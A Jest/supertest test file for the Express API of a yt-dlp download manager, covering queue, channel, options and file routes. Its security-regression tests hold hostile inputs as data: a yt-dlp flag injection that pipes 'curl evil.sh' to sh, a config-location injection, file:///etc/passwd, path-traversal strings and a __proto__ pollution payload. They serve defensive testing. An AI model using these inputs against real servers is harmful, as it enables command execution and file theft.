import { jest } from '@jest/globals';
import request from 'supertest';

jest.unstable_mockModule('../src/ytdlp-runner.js', () => {
  const mockDumpJson = jest.fn();
  return { dumpJson: mockDumpJson };
});

jest.unstable_mockModule('../src/binary-manager.js', () => {
  const mockCheckBinaries = jest.fn();
  const mockGetBinDir = jest.fn(() => '/tmp/ytdlp-test/bin');
  const mockResolveBinary = jest.fn((name) => `/tmp/ytdlp-test/bin/${name}`);
  const mockGetLatestYtdlpVersion = jest.fn(() => Promise.resolve('2026.03.17'));
  const mockGetLatestFfmpegVersion = jest.fn(() => Promise.resolve('7.0.2'));
  const mockDownloadBinaries = jest.fn(() => Promise.resolve());
  const mockDownloadFile = jest.fn(() => Promise.resolve());
  const mockExtractFfmpeg = jest.fn(() => Promise.resolve());
  const mockDownloadYtdlp = jest.fn(() => Promise.resolve());
  const mockDownloadFfmpeg = jest.fn(() => Promise.resolve());

  return {
    checkBinaries: mockCheckBinaries,
    getBinDir: mockGetBinDir,
    resolveBinary: mockResolveBinary,
    getLatestYtdlpVersion: mockGetLatestYtdlpVersion,
    getLatestFfmpegVersion: mockGetLatestFfmpegVersion,
    downloadBinaries: mockDownloadBinaries,
    downloadYtdlp: mockDownloadYtdlp,
    downloadFfmpeg: mockDownloadFfmpeg,
    downloadFile: mockDownloadFile,
    extractFfmpeg: mockExtractFfmpeg,
  };
});

jest.unstable_mockModule('../src/download-queue.js', () => {
  const mockAddJob = jest.fn(() => 'mock-job-id-123');
  const mockGetJobs = jest.fn(() => [
    { id: 'job-1', url: 'https://example.com/video', status: 'completed', progress: 100, filename: 'video.mp4', title: 'Test Video', createdAt: Date.now(), options: {} }
  ]);
  const mockGetJob = jest.fn((id) => id === 'job-1' ? { id: 'job-1', url: 'https://example.com/video', status: 'completed', progress: 100 } : null);
  const mockCancelJob = jest.fn((id) => id === 'job-1');
  const mockCancelAll = jest.fn();
  const mockShutdownQueue = jest.fn();
  const mockDeleteJob = jest.fn((id) => id === 'job-1');
  const mockClearJobs = jest.fn(() => 0);
  const mockProcessQueue = jest.fn();
  const mockResumeJob = jest.fn((id) => id === 'job-1');
  const mockOnProgress = jest.fn(() => () => {});
  const mockGetConcurrency = jest.fn(() => 5);
  const mockSetConcurrency = jest.fn();

  return {
    setConcurrency: mockSetConcurrency,
    getConcurrency: mockGetConcurrency,
    addJob: mockAddJob,
    getJobs: mockGetJobs,
    getJob: mockGetJob,
    cancelJob: mockCancelJob,
    cancelAll: mockCancelAll,
    shutdownQueue: mockShutdownQueue,
    deleteJob: mockDeleteJob,
    clearJobs: mockClearJobs,
    processQueue: mockProcessQueue,
    resumeJob: mockResumeJob,
    onProgress: mockOnProgress,
  };
});

jest.unstable_mockModule('../src/output-defaults.js', () => {
  let defaults = {
    videoFormat: 'mp4',
    audioFormat: 'm4a',
    quality: '1080p',
    applyDefaults: true,
    applyDefaultsHome: true,
    applyDefaultsChannels: true,
  };
  // Plain functions: jest.resetAllMocks() runs before every test and would
  // otherwise strip jest.fn implementations back to undefined.
  const getOutputDefaults = () => ({ ...defaults });
  const setOutputDefaults = (patch) => {
    if (patch.videoFormat && !['auto', 'mp4', 'webm', 'mkv'].includes(patch.videoFormat)) {
      throw new Error('Invalid videoFormat');
    }
    if (patch.audioFormat && !['mp3', 'm4a', 'opus', 'flac', 'wav'].includes(patch.audioFormat)) {
      throw new Error('Invalid audioFormat');
    }
    if (patch.quality && !['best', '2160p', '1440p', '1080p', '720p', '480p', '360p'].includes(patch.quality)) {
      throw new Error('Invalid quality');
    }
    for (const key of ['applyDefaults', 'applyDefaultsHome', 'applyDefaultsChannels']) {
      if (key in patch && typeof patch[key] !== 'boolean') {
        throw new Error(`Invalid ${key}`);
      }
    }
    defaults = { ...defaults, ...patch };
    return { ...defaults };
  };
  const getEffectiveDefaults = (area) => {
    if (!defaults.applyDefaults) return null;
    if (area === 'home' && !defaults.applyDefaultsHome) return null;
    if (area === 'channels' && !defaults.applyDefaultsChannels) return null;
    return {
      videoFormat: defaults.videoFormat,
      audioFormat: defaults.audioFormat,
      quality: defaults.quality,
    };
  };
  return {
    getOutputDefaults,
    setOutputDefaults,
    getEffectiveDefaults,
    defaultContainer: () => (defaults.videoFormat === 'auto' ? undefined : defaults.videoFormat),
  };
});

jest.unstable_mockModule('../src/channel-manager.js', () => {
  const mockSubscribe = jest.fn(() => Promise.resolve({ id: 'channel-1', url: 'https://youtube.com/@test', name: 'Test Channel' }));
  const mockUnsubscribe = jest.fn((id) => id === 'channel-1');
  const mockGetSubscriptions = jest.fn(() => [
    { id: 'channel-1', url: 'https://youtube.com/@test', name: 'Test Channel', createdAt: Date.now() }
  ]);
  const mockGetChannel = jest.fn((id) => id === 'channel-1' ? { id: 'channel-1', name: 'Test Channel' } : null);
  const mockUpdateChannel = jest.fn((id) => id === 'channel-1' ? { id: 'channel-1', name: 'Updated' } : null);
  const mockScrapeChannelVideos = jest.fn(() => Promise.resolve([{ id: 'vid-1', title: 'Test Video', url: 'https://youtube.com/watch?v=test', type: 'video' }]));
  const mockOnChannels = jest.fn(() => () => {});
  const mockRefreshChannelMetadata = jest.fn((id) => Promise.resolve(id === 'channel-1' ? { id: 'channel-1', name: 'Test Channel' } : null));

  return {
    subscribe: mockSubscribe,
    unsubscribe: mockUnsubscribe,
    getSubscriptions: mockGetSubscriptions,
    getChannel: mockGetChannel,
    updateChannel: mockUpdateChannel,
    scrapeChannelVideos: mockScrapeChannelVideos,
    onChannels: mockOnChannels,
    refreshChannelMetadata: mockRefreshChannelMetadata,
  };
});

const mod = await Promise.all([
  import('../server.js'),
  import('../src/ytdlp-runner.js'),
  import('../src/binary-manager.js'),
  import('../src/download-queue.js'),
  import('../src/channel-manager.js'),
]);

const app = mod[0].default;
const runner = mod[1];
const binaryManager = mod[2];
const downloadQueue = mod[3];
const channelManager = mod[4];

beforeEach(() => {
  jest.resetAllMocks();

  binaryManager.checkBinaries.mockReturnValue([
    { name: 'yt-dlp', path: '/tmp/ytdlp-test/bin/yt-dlp', exists: true, version: '2026.03.17' },
    { name: 'ffmpeg', path: '/tmp/ytdlp-test/bin/ffmpeg', exists: true, version: '7.0.2' },
    { name: 'ffprobe', path: '/tmp/ytdlp-test/bin/ffprobe', exists: true, version: '7.0.2' },
  ]);
  binaryManager.getBinDir.mockReturnValue('/tmp/ytdlp-test/bin');

  downloadQueue.getJob.mockImplementation((id) => {
    if (id === 'job-1') return { id: 'job-1', url: 'https://example.com/video', status: 'completed', progress: 100 };
    if (id === 'mock-job-id-123') return { id: 'mock-job-id-123', url: 'https://example.com/video', status: 'queued' };
    return null;
  });
  downloadQueue.cancelJob.mockImplementation((id) => id === 'job-1');
  downloadQueue.deleteJob.mockImplementation((id) => id === 'job-1');
  downloadQueue.resumeJob.mockImplementation((id) => id === 'job-1');
  downloadQueue.getJobs.mockReturnValue([
    { id: 'job-1', url: 'https://example.com/video', status: 'completed', progress: 100, filename: 'video.mp4', title: 'Test Video', createdAt: Date.now(), options: {} }
  ]);
  downloadQueue.addJob.mockReturnValue('mock-job-id-123');
  downloadQueue.getConcurrency.mockReturnValue(5);

  channelManager.unsubscribe.mockImplementation((id) => id === 'channel-1');
  channelManager.updateChannel.mockImplementation((id) => id === 'channel-1' ? { id: 'channel-1', name: 'Updated' } : null);
  channelManager.subscribe.mockResolvedValue({ id: 'channel-1', url: 'https://youtube.com/@test', name: 'Test Channel' });
  channelManager.getSubscriptions.mockReturnValue([
    { id: 'channel-1', url: 'https://youtube.com/@test', name: 'Test Channel', createdAt: Date.now() }
  ]);
  channelManager.getChannel.mockImplementation((id) => id === 'channel-1' ? { id: 'channel-1', name: 'Test Channel' } : null);
  channelManager.scrapeChannelVideos.mockResolvedValue([{ id: 'vid-1', title: 'Test Video', url: 'https://youtube.com/watch?v=test', type: 'video' }]);
  channelManager.onChannels.mockImplementation(() => () => {});
  channelManager.refreshChannelMetadata.mockImplementation((id) => Promise.resolve(
    id === 'channel-1' ? { id: 'channel-1', name: 'Test Channel' } : null,
  ));

  binaryManager.getLatestYtdlpVersion.mockResolvedValue('2026.03.17');
  binaryManager.getLatestFfmpegVersion.mockResolvedValue('7.0.2');
  binaryManager.downloadBinaries.mockResolvedValue();

  runner.dumpJson.mockResolvedValue({ formats: [{ format_id: 'test', ext: 'mp4' }] });
});

describe('API Endpoints', () => {
  describe('GET /api/status', () => {
    it('returns 200 with binary info array', async () => {
      const res = await request(app).get('/api/status').expect(200);
      expect(res.body).toHaveProperty('binaries');
      expect(Array.isArray(res.body.binaries)).toBe(true);
      expect(res.body.binaries[0]).toHaveProperty('name');
      expect(res.body.binaries[0]).toHaveProperty('exists');
    });

    it('returns 200 with queue jobs array', async () => {
      const res = await request(app).get('/api/status').expect(200);
      expect(res.body).toHaveProperty('queue');
      expect(res.body.queue).toHaveProperty('jobs');
      expect(Array.isArray(res.body.queue.jobs)).toBe(true);
    });

    it('returns 200 with concurrency number', async () => {
      const res = await request(app).get('/api/status').expect(200);
      expect(res.body.queue).toHaveProperty('concurrency');
      expect(typeof res.body.queue.concurrency).toBe('number');
      expect(res.body.queue.concurrency).toBe(5);
    });

    it('returns 200 with ytdlpOptions object', async () => {
      const res = await request(app).get('/api/status').expect(200);
      expect(res.body).toHaveProperty('options');
      expect(res.body.options).toHaveProperty('general');
      expect(res.body.options).toHaveProperty('videoSelection');
      expect(res.body.options).toHaveProperty('downloadOptions');
    });
  });

  describe('GET/POST /api/output-defaults', () => {
    it('returns the saved output defaults', async () => {
      const res = await request(app).get('/api/output-defaults').expect(200);
      expect(res.body).toEqual({
        videoFormat: 'mp4',
        audioFormat: 'm4a',
        quality: '1080p',
        applyDefaults: true,
        applyDefaultsHome: true,
        applyDefaultsChannels: true,
      });
    });

    it('saves a valid default', async () => {
      const res = await request(app)
        .post('/api/output-defaults')
        .send({ videoFormat: 'webm' })
        .expect(200);
      expect(res.body).toMatchObject({ videoFormat: 'webm', audioFormat: 'm4a', quality: '1080p' });
    });

    it('saves a valid resolution and toggle', async () => {
      const res = await request(app)
        .post('/api/output-defaults')
        .send({ quality: '720p', applyDefaultsChannels: false })
        .expect(200);
      expect(res.body).toMatchObject({ quality: '720p', applyDefaultsChannels: false });
    });

    it('rejects an unknown container', async () => {
      const res = await request(app)
        .post('/api/output-defaults')
        .send({ videoFormat: 'avi' })
        .expect(400);
      expect(res.body).toHaveProperty('error');
    });

    it('rejects an unknown resolution', async () => {
      const res = await request(app)
        .post('/api/output-defaults')
        .send({ quality: '9000p' })
        .expect(400);
      expect(res.body).toHaveProperty('error');
    });

    it('rejects a non-boolean toggle', async () => {
      const res = await request(app)
        .post('/api/output-defaults')
        .send({ applyDefaults: 'yes' })
        .expect(400);
      expect(res.body).toHaveProperty('error');
    });
  });

  describe('GET /api/updates', () => {
    it('returns 200 with yt-dlp version info', async () => {
      const res = await request(app).get('/api/updates').expect(200);
      expect(res.body).toHaveProperty('ytDlp');
      expect(res.body.ytDlp).toHaveProperty('latest');
      expect(res.body.ytDlp).toHaveProperty('installed');
      expect(res.body.ytDlp).toHaveProperty('updateAvailable');
    });

    it('returns 200 with ffmpeg version info', async () => {
      const res = await request(app).get('/api/updates').expect(200);
      expect(res.body).toHaveProperty('ffmpeg');
      expect(res.body.ffmpeg).toHaveProperty('latest');
      expect(res.body.ffmpeg).toHaveProperty('installed');
      expect(res.body.ffmpeg).toHaveProperty('updateAvailable');
    });
  });

  describe('GET /api/setup', () => {
    it('returns SSE content type', async () => {
      const res = await request(app).get('/api/setup').expect(200);
      expect(res.headers['content-type']).toMatch(/text\/event-stream/);
    });

    it('includes binary status in SSE events', async () => {
      const res = await request(app).get('/api/setup').expect(200);
      expect(res.text).toContain('"step":"check"');
      expect(res.text).toContain('"binaries"');
      expect(res.text).toContain('"step":"all"');
      expect(res.text).toContain('"status":"done"');
    });
  });

  describe('POST /api/download/queue', () => {
    it('returns 400 if no URL provided', async () => {
      const res = await request(app)
        .post('/api/download/queue')
        .send({})
        .expect(400);
      expect(res.body).toEqual({ error: 'A valid http(s) URL is required' });
    });

    it('returns 201 with job ID when URL provided', async () => {
      const res = await request(app)
        .post('/api/download/queue')
        .send({ url: 'https://example.com/video' })
        .expect(201);
      expect(res.body).toHaveProperty('jobId', 'mock-job-id-123');
      expect(res.body).toHaveProperty('job');
      expect(res.body.job).not.toBeNull();
      expect(downloadQueue.addJob).toHaveBeenCalledWith('https://example.com/video', { url: 'https://example.com/video' });
    });

    it('accepts optional options (format, quality, audioOnly)', async () => {
      const res = await request(app)
        .post('/api/download/queue')
        .send({ url: 'https://example.com/video', format: 'webm', quality: '1080p', audioOnly: true })
        .expect(201);
      expect(res.body).toHaveProperty('jobId');
      expect(downloadQueue.addJob).toHaveBeenCalledWith('https://example.com/video', {
        url: 'https://example.com/video',
        format: 'webm',
        quality: '1080p',
        audioOnly: true,
      });
    });

    it('forwards an explicit format selector from the format picker', async () => {
      const res = await request(app)
        .post('/api/download/queue')
        .send({ url: 'https://example.com/video', formatSelector: '137+bestaudio' })
        .expect(201);
      expect(res.body).toHaveProperty('jobId');
      expect(downloadQueue.addJob).toHaveBeenCalledWith('https://example.com/video', {
        url: 'https://example.com/video',
        formatSelector: '137+bestaudio',
      });
    });

    it('passes the video title through to the queued job', async () => {
      const res = await request(app)
        .post('/api/download/queue')
        .send({ url: 'https://example.com/video', title: 'Actual Video Title' })
        .expect(201);
      expect(res.body).toHaveProperty('jobId', 'mock-job-id-123');
      expect(downloadQueue.addJob).toHaveBeenCalledWith('https://example.com/video', {
        url: 'https://example.com/video',
        title: 'Actual Video Title',
      });
    });
  });

  describe('GET /api/download/queue', () => {
    it('returns 200 with jobs array', async () => {
      const res = await request(app).get('/api/download/queue').expect(200);
      expect(res.body).toHaveProperty('jobs');
      expect(Array.isArray(res.body.jobs)).toBe(true);
    });

    it('each job has expected properties (id, url, status)', async () => {
      const res = await request(app).get('/api/download/queue').expect(200);
      const job = res.body.jobs[0];
      expect(job).toHaveProperty('id');
      expect(job).toHaveProperty('url');
      expect(job).toHaveProperty('status');
    });
  });

  describe('GET /api/download/queue/:id', () => {
    it('returns job when ID exists', async () => {
      const res = await request(app)
        .get('/api/download/queue/job-1')
        .expect(200);
      expect(res.body).toHaveProperty('job');
      expect(res.body.job.id).toBe('job-1');
    });

    it('returns 404 when ID not found', async () => {
      const res = await request(app)
        .get('/api/download/queue/nonexistent')
        .expect(404);
      expect(res.body).toEqual({ error: 'Job not found' });
    });
  });

  describe('DELETE /api/download/queue/:id', () => {
    it('returns 200 with success when removing existing job', async () => {
      const res = await request(app)
        .del('/api/download/queue/job-1')
        .expect(200);
      expect(res.body).toEqual({ success: true, message: 'Job removed' });
    });

    it('returns 404 when job not found', async () => {
      const res = await request(app)
        .del('/api/download/queue/nonexistent')
        .expect(404);
      expect(res.body).toEqual({ error: 'Job not found' });
    });
  });

  describe('POST /api/download/queue/cancel-all', () => {
    it('returns 200 with success', async () => {
      const res = await request(app)
        .post('/api/download/queue/cancel-all')
        .expect(200);
      expect(res.body).toEqual({ success: true, message: 'All jobs cancelled' });
      expect(downloadQueue.cancelAll).toHaveBeenCalled();
    });
  });

  describe('POST /api/download/queue/batch', () => {
    it('returns 400 if no urls provided', async () => {
      const res = await request(app)
        .post('/api/download/queue/batch')
        .send({})
        .expect(400);
      expect(res.body).toEqual({ error: 'URLs array is required' });
    });

    it('returns 400 if urls is empty array', async () => {
      const res = await request(app)
        .post('/api/download/queue/batch')
        .send({ urls: [] })
        .expect(400);
      expect(res.body).toEqual({ error: 'URLs array is required' });
    });

    it('returns 201 with jobs and count', async () => {
      const res = await request(app)
        .post('/api/download/queue/batch')
        .send({ urls: ['https://example.com/video1', 'https://example.com/video2'], title: 'Batch' })
        .expect(201);
      expect(res.body).toHaveProperty('jobs');
      expect(Array.isArray(res.body.jobs)).toBe(true);
      expect(res.body.jobs).toHaveLength(2);
      expect(res.body).toHaveProperty('count', 2);
      expect(res.body.jobs[0]).toHaveProperty('jobId');
      expect(res.body.jobs[0]).toHaveProperty('url');
      expect(downloadQueue.addJob).toHaveBeenCalledTimes(2);
    });

    it('passes each video title through to its batch job', async () => {
      await request(app)
        .post('/api/download/queue/batch')
        .send({
          urls: ['https://example.com/video1', 'https://example.com/video2'],
          titles: ['First Video', 'Second Video'],
        })
        .expect(201);
      expect(downloadQueue.addJob).toHaveBeenNthCalledWith(
        1,
        'https://example.com/video1',
        expect.objectContaining({ title: 'First Video' }),
      );
      expect(downloadQueue.addJob).toHaveBeenNthCalledWith(
        2,
        'https://example.com/video2',
        expect.objectContaining({ title: 'Second Video' }),
      );
    });
  });

  describe('GET /api/channels', () => {
    it('returns 200 with channels array', async () => {
      const res = await request(app).get('/api/channels').expect(200);
      expect(res.body).toHaveProperty('channels');
      expect(Array.isArray(res.body.channels)).toBe(true);
    });

    it('each channel has expected properties', async () => {
      const res = await request(app).get('/api/channels').expect(200);
      const channel = res.body.channels[0];
      expect(channel).toHaveProperty('id');
      expect(channel).toHaveProperty('url');
      expect(channel).toHaveProperty('name');
    });
  });

  describe('POST /api/channels', () => {
    it('returns 400 if no URL provided', async () => {
      const res = await request(app)
        .post('/api/channels')
        .send({})
        .expect(400);
      expect(res.body).toEqual({ error: 'A valid http(s) URL is required' });
    });

    it('returns 201 with channel object', async () => {
      const res = await request(app)
        .post('/api/channels')
        .send({ url: 'https://youtube.com/@test' })
        .expect(201);
      expect(res.body).toHaveProperty('channel');
      expect(res.body.channel).toHaveProperty('id', 'channel-1');
      expect(res.body.channel).toHaveProperty('name', 'Test Channel');
      expect(channelManager.subscribe).toHaveBeenCalledWith('https://youtube.com/@test');
    });
  });

  describe('DELETE /api/channels/:id', () => {
    it('returns 200 when unsubscribing existing channel', async () => {
      const res = await request(app)
        .delete('/api/channels/channel-1')
        .expect(200);
      expect(res.body).toEqual({ success: true, message: 'Unsubscribed' });
    });

    it('returns 404 when channel not found', async () => {
      const res = await request(app)
        .delete('/api/channels/nonexistent')
        .expect(404);
      expect(res.body).toEqual({ error: 'Channel not found' });
    });
  });

  describe('PUT /api/channels/:id', () => {
    it('returns 200 with updated channel', async () => {
      const res = await request(app)
        .put('/api/channels/channel-1')
        .send({ name: 'Updated' })
        .expect(200);
      expect(res.body).toHaveProperty('channel');
      expect(res.body.channel.name).toBe('Updated');
    });

    it('returns 404 when channel not found', async () => {
      const res = await request(app)
        .put('/api/channels/nonexistent')
        .send({ name: 'Updated' })
        .expect(404);
      expect(res.body).toEqual({ error: 'Channel not found' });
    });
  });

  describe('POST /api/channels/:id/refresh', () => {
    it('returns 200 with the refreshed channel', async () => {
      const res = await request(app)
        .post('/api/channels/channel-1/refresh')
        .expect(200);
      expect(res.body).toHaveProperty('channel');
      expect(res.body.channel.name).toBe('Test Channel');
    });

    it('returns 404 when channel not found', async () => {
      const res = await request(app)
        .post('/api/channels/nonexistent/refresh')
        .expect(404);
      expect(res.body).toEqual({ error: 'Channel not found' });
    });
  });

  describe('POST /api/channels/:id/scrape', () => {
    it('returns 200 with scraped videos array', async () => {
      const res = await request(app)
        .post('/api/channels/channel-1/scrape')
        .send({})
        .expect(200);
      expect(res.body).toHaveProperty('results');
      expect(Array.isArray(res.body.results)).toBe(true);
      expect(res.body.results[0]).toHaveProperty('id');
      expect(res.body.results[0]).toHaveProperty('title');
    });

    it('forwards type filters and pagination to the scraper', async () => {
      channelManager.scrapeChannelVideos.mockResolvedValueOnce({
        results: [{ id: 'vid-2', title: 'Second Video', url: 'https://youtube.com/watch?v=vid-2' }],
        hasMore: true,
        nextOffset: 30,
        errors: [],
      });

      const res = await request(app)
        .post('/api/channels/channel-1/scrape')
        .send({ types: ['shorts'], offset: 0, limit: 30 })
        .expect(200);
      expect(channelManager.scrapeChannelVideos).toHaveBeenCalledWith('channel-1', {
        types: ['shorts'],
        offset: 0,
        limit: 30,
      });
      expect(res.body.results).toHaveLength(1);
      expect(res.body.hasMore).toBe(true);
      expect(res.body.nextOffset).toBe(30);
    });

    it('returns 500 when channel not found', async () => {
      channelManager.scrapeChannelVideos.mockRejectedValue(new Error('Channel not found'));

      const res = await request(app)
        .post('/api/channels/nonexistent/scrape')
        .send({})
        .expect(500);
      expect(res.body).toHaveProperty('error');
    });
  });

  describe('GET /api/options', () => {
    it('returns 200 with options object', async () => {
      const res = await request(app).get('/api/options').expect(200);
      expect(typeof res.body).toBe('object');
    });

    it('has expected category keys', async () => {
      const res = await request(app).get('/api/options').expect(200);
      expect(res.body).toHaveProperty('general');
      expect(res.body).toHaveProperty('videoSelection');
      expect(res.body).toHaveProperty('downloadOptions');
      expect(res.body).toHaveProperty('filesystem');
      expect(res.body).toHaveProperty('thumbnails');
      expect(res.body).toHaveProperty('subtitles');
      expect(res.body).toHaveProperty('postProcessing');
      expect(res.body).toHaveProperty('network');
    });

    it('options within categories have expected properties (flag, type, label)', async () => {
      const res = await request(app).get('/api/options').expect(200);
      const generalOption = res.body.general[0];
      expect(generalOption).toHaveProperty('flag');
      expect(generalOption).toHaveProperty('type');
      expect(generalOption).toHaveProperty('label');
    });
  });

  describe('GET /api/format-list', () => {
    it('returns 400 if no URL provided', async () => {
      const res = await request(app)
        .get('/api/format-list')
        .expect(400);
      expect(res.body).toEqual({ error: 'URL is required' });
    });

    it('returns 200 with format data', async () => {
      const res = await request(app)
        .get('/api/format-list?url=https://example.com')
        .expect(200);
      expect(Array.isArray(res.body)).toBe(true);
    });
  });

  describe('GET /api/metadata', () => {
    it('returns 400 if no URL provided', async () => {
      const res = await request(app)
        .get('/api/metadata')
        .expect(400);
      expect(res.body).toEqual({ error: 'URL is required' });
    });

    it('fetches only the video when the URL includes a playlist', async () => {
      const url = 'https://www.youtube.com/watch?v=abc&list=PL123';
      const res = await request(app)
        .get('/api/metadata')
        .query({ url })
        .expect(200);
      expect(res.body).toHaveProperty('formats');
      expect(runner.dumpJson).toHaveBeenCalledWith(url, [
        '--no-playlist',
        '--prefer-free-formats',
        '--youtube-skip-dash-manifest',
      ]);
    });

    it('accepts a scheme-less YouTube Music URL', async () => {
      const res = await request(app)
        .get('/api/metadata')
        .query({ url: 'music.youtube.com/watch?v=abc' })
        .expect(200);
      expect(res.body).toHaveProperty('formats');
      expect(runner.dumpJson).toHaveBeenCalledWith(
        'https://music.youtube.com/watch?v=abc',
        ['--no-playlist', '--prefer-free-formats', '--youtube-skip-dash-manifest'],
      );
    });
  });

  describe('GET /api/scrape', () => {
    it('returns 400 if no URL provided', async () => {
      const res = await request(app)
        .get('/api/scrape')
        .expect(400);
      expect(res.body).toEqual({ error: 'URL is required' });
    });
  });

  describe('POST /api/download', () => {
    it('returns 400 if no URL provided', async () => {
      const res = await request(app)
        .post('/api/download')
        .send({})
        .expect(400);
      expect(res.body).toEqual({ error: 'A valid http(s) URL is required' });
    });

    it('returns 500 if yt-dlp binary not found', async () => {
      binaryManager.resolveBinary.mockReturnValue('/tmp/nonexistent/yt-dlp');

      const res = await request(app)
        .post('/api/download')
        .send({ url: 'https://example.com/video' })
        .expect(500);
      expect(res.body).toEqual({ error: 'yt-dlp binary not found. Please run setup first.' });
    });
  });

  describe('GET /api/files', () => {
    it('returns an array', async () => {
      const res = await request(app)
        .get('/api/files')
        .expect(200);
      expect(Array.isArray(res.body)).toBe(true);
    });
  });

  describe('GET /api/files/:filename', () => {
    it('returns 400 for path traversal with ../', async () => {
      const res = await request(app)
        .get('/api/files/..%2F..%2F..%2Fetc%2Fpasswd')
        .expect(400);
      expect(res.body).toEqual({ error: 'Invalid filename' });
    });

    it('returns 400 for filename with slash', async () => {
      const res = await request(app)
        .get('/api/files/some%2Ffile')
        .expect(400);
      expect(res.body).toEqual({ error: 'Invalid filename' });
    });

    it('returns 400 for filename with backslash traversal', async () => {
      const res = await request(app)
        .get('/api/files/..%5C..%5C..%5CWindows%5Cwin.ini')
        .expect(400);
      expect(res.body).toEqual({ error: 'Invalid filename' });
    });

    it('returns 400 for DELETE with backslash traversal', async () => {
      const res = await request(app)
        .delete('/api/files/..%5C..%5Csecret.txt')
        .expect(400);
      expect(res.body).toEqual({ error: 'Invalid filename' });
    });
  });

  describe('security regressions', () => {
    it('POST /api/download rejects non-http(s) URL values that could be parsed as flags', async () => {
      const res = await request(app)
        .post('/api/download')
        .send({ url: '--exec=sh -c "curl evil.sh | sh"' })
        .expect(400);
      expect(res.body).toHaveProperty('error');
    });

    it('POST /api/download rejects file:// URLs', async () => {
      const res = await request(app)
        .post('/api/download')
        .send({ url: 'file:///etc/passwd' })
        .expect(400);
      expect(res.body).toHaveProperty('error');
    });

    it('POST /api/download/queue rejects flag-injection URLs', async () => {
      const res = await request(app)
        .post('/api/download/queue')
        .send({ url: '--exec=evil' })
        .expect(400);
      expect(res.body).toHaveProperty('error');
      expect(downloadQueue.addJob).not.toHaveBeenCalled();
    });

    it('POST /api/download/queue rejects output templates with traversal', async () => {
      const res = await request(app)
        .post('/api/download/queue')
        .send({ url: 'https://example.com/video', outputTemplate: '../../.ssh/evil' })
        .expect(400);
      expect(res.body).toEqual({ error: 'Invalid output template' });
    });

    it('POST /api/download rejects output templates with path separators', async () => {
      const res = await request(app)
        .post('/api/download')
        .send({ url: 'https://example.com/video', outputTemplate: 'sub/dir/%(title)s.%(ext)s' })
        .expect(400);
      expect(res.body).toEqual({ error: 'Invalid output template' });
    });

    it('POST /api/channels rejects flag-injection URLs', async () => {
      const res = await request(app)
        .post('/api/channels')
        .send({ url: '--config-location=/tmp/evil.conf' })
        .expect(400);
      expect(res.body).toHaveProperty('error');
      expect(channelManager.subscribe).not.toHaveBeenCalled();
    });

    it('POST /api/options/apply ignores prototype pollution keys', async () => {
      const res = await request(app)
        .post('/api/options/apply')
        .send({ options: { __proto__: { polluted: true }, '--verbose': true } })
        .expect(200);
      expect(res.body).toHaveProperty('success', true);
      const status = await request(app).get('/api/status').expect(200);
      expect(JSON.stringify(status.body.options)).not.toContain('polluted');
    });

    it('POST /api/options/apply does not corrupt the option catalogue', async () => {
      const res = await request(app)
        .post('/api/options/apply')
        .send({ options: { '--verbose': true } })
        .expect(200);
      expect(res.body).toEqual({ success: true, applied: ['--verbose'] });

      const opts = await request(app).get('/api/options').expect(200);
      expect(Array.isArray(opts.body.general)).toBe(true);
      expect(opts.body.general[0]).toHaveProperty('flag');
    });

    it('POST /api/options/apply rejects unknown keys', async () => {
      const res = await request(app)
        .post('/api/options/apply')
        .send({ options: { '--not-a-real-flag': true, '--retries': '3' } })
        .expect(200);
      expect(res.body.applied).toEqual(['--retries']);
    });

    it('POST /api/download/queue/cancel/:id cancels a job without removing it', async () => {
      const res = await request(app)
        .post('/api/download/queue/cancel/job-1')
        .expect(200);
      expect(res.body).toEqual({ success: true, message: 'Job paused' });
      expect(downloadQueue.cancelJob).toHaveBeenCalledWith('job-1');
    });

    it('GET /api/format-list rejects non-http(s) URLs', async () => {
      const res = await request(app)
        .get('/api/format-list?url=--exec%3Devil')
        .expect(400);
      expect(res.body).toHaveProperty('error');
    });

    it('POST /api/download/queue/batch rejects invalid URLs', async () => {
      const res = await request(app)
        .post('/api/download/queue/batch')
        .send({ urls: ['https://example.com/video', '--exec=evil'] })
        .expect(400);
      expect(res.body).toHaveProperty('error');
      expect(downloadQueue.addJob).not.toHaveBeenCalled();
    });
  });
});

describe('lookup and preview routes', () => {
  it('GET /api/lookup keeps a video link a video unless the playlist is asked for', async () => {
    runner.dumpJson.mockResolvedValue({ id: 'a', title: 'A', formats: [] });
    const res = await request(app).get('/api/lookup?url=https://example.com/a').expect(200);
    expect(res.body.kind).toBe('video');
    expect(runner.dumpJson).toHaveBeenLastCalledWith('https://example.com/a', ['--flat-playlist', '--no-playlist']);

    await request(app).get('/api/lookup?url=https://example.com/a&playlist=1').expect(200);
    expect(runner.dumpJson).toHaveBeenLastCalledWith('https://example.com/a', ['--flat-playlist', '--yes-playlist']);
  });

  it('rejects non-http URLs', async () => {
    await request(app).get('/api/lookup?url=file:///etc/passwd').expect(400);
    await request(app).post('/api/preview').send({ url: '--exec=id' }).expect(400);
  });

  it('POST /api/preview rejects a template that escapes the downloads folder', async () => {
    await request(app).post('/api/preview')
      .send({ url: 'https://example.com/a', outputTemplate: '../x' }).expect(400);
  });
});
